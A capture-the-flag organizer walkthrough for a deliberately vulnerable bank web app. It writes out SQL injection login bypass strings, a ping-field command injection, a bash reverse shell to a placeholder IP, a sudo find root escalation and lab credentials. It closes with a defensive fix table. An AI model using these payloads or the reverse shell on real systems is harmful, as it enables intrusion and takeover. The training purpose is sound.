# SunkCost: Organizer Walkthrough (SPOILERS)

Attack path: **recon → SQLi login bypass → command injection → password reuse → sudo find → root**

## Progressive hints (give these out one at a time)

1. Read the page source on the homepage, and check `/robots.txt`.
2. What happens if you type a single quote `'` into the username field?
3. Admins get an extra tool. What does it actually run on the server?
4. Developers love leaving credentials in config files. Do people reuse passwords?
5. `sudo -l`, then look it up on GTFOBins.

## Step 1: Recon

- `/robots.txt` reveals `/admin/tools` and `/login`.
- The homepage source has an HTML comment: *"new login page still uses the old query builder."*
- `/admin/tools` returns 403 when you aren't logged in.

## Step 2: SQL injection auth bypass

Entering `'` as the username shows a verbose SQLite error, which confirms the injection.

| Field | Value |
|---|---|
| Username | `admin'-- -` |
| Password | anything |

`' OR 1=1-- -` also works, because the first row in the table is the admin. The query becomes:

```sql
SELECT ... FROM users WHERE username = 'admin'-- -' AND password = '...'
```

You land on the dashboard as **Branch Administrator** with an **Admin Tools** link.

## Step 3: Command injection → shell as `bankweb`

Admin Tools → *Branch Connectivity Check* runs `ping -c 2 -W 1 <input>` through a shell, and the output is shown on the page.

```
127.0.0.1; id
127.0.0.1; cat /opt/bank/config.py
```

Output is reflected, so a reverse shell is optional. For one, start a listener on your machine and use:

```
127.0.0.1; bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1'
```

From a Docker container, the host is usually reachable at `172.17.0.1`.

## Step 4: Password reuse → `teller` → user.txt

`/opt/bank/config.py` contains:

```python
CORE_API_USER = "teller"
CORE_API_PASS = "Overdraft2026!"
```

`teller` reuses that password for SSH:

```bash
ssh -p 2222 teller@127.0.0.1      # password: Overdraft2026!
cat ~/user.txt
```

## Step 5: Privesc via sudo find → root.txt

```bash
teller@sunkcost:~$ sudo -l
    (root) NOPASSWD: /usr/bin/find

sudo find . -exec /bin/bash \; -quit
cat /root/root.txt
```

## Vulnerability summary (for the debrief)

| # | Vuln | Location | Fix |
|---|---|---|---|
| 1 | Information disclosure | HTML comment, robots.txt | Strip dev comments; robots.txt is not access control |
| 2 | SQL injection | `/login` (f-string query) | Parameterized queries (`?` placeholders) |
| 3 | Verbose errors | `/login` | Generic error messages |
| 4 | OS command injection | `/admin/tools` (`shell=True`) | Pass an argument list without a shell, and validate the input as an IP or hostname |
| 5 | Plaintext secrets in code | `/opt/bank/config.py` | Secrets manager or environment variables with tight file permissions |
| 6 | Password reuse | `teller` | Unique passwords for each account |
| 7 | Over-permissive sudo | `/etc/sudoers.d/teller` | Never grant sudo on binaries that can run commands (`find`, `vim`, `less`, …) |
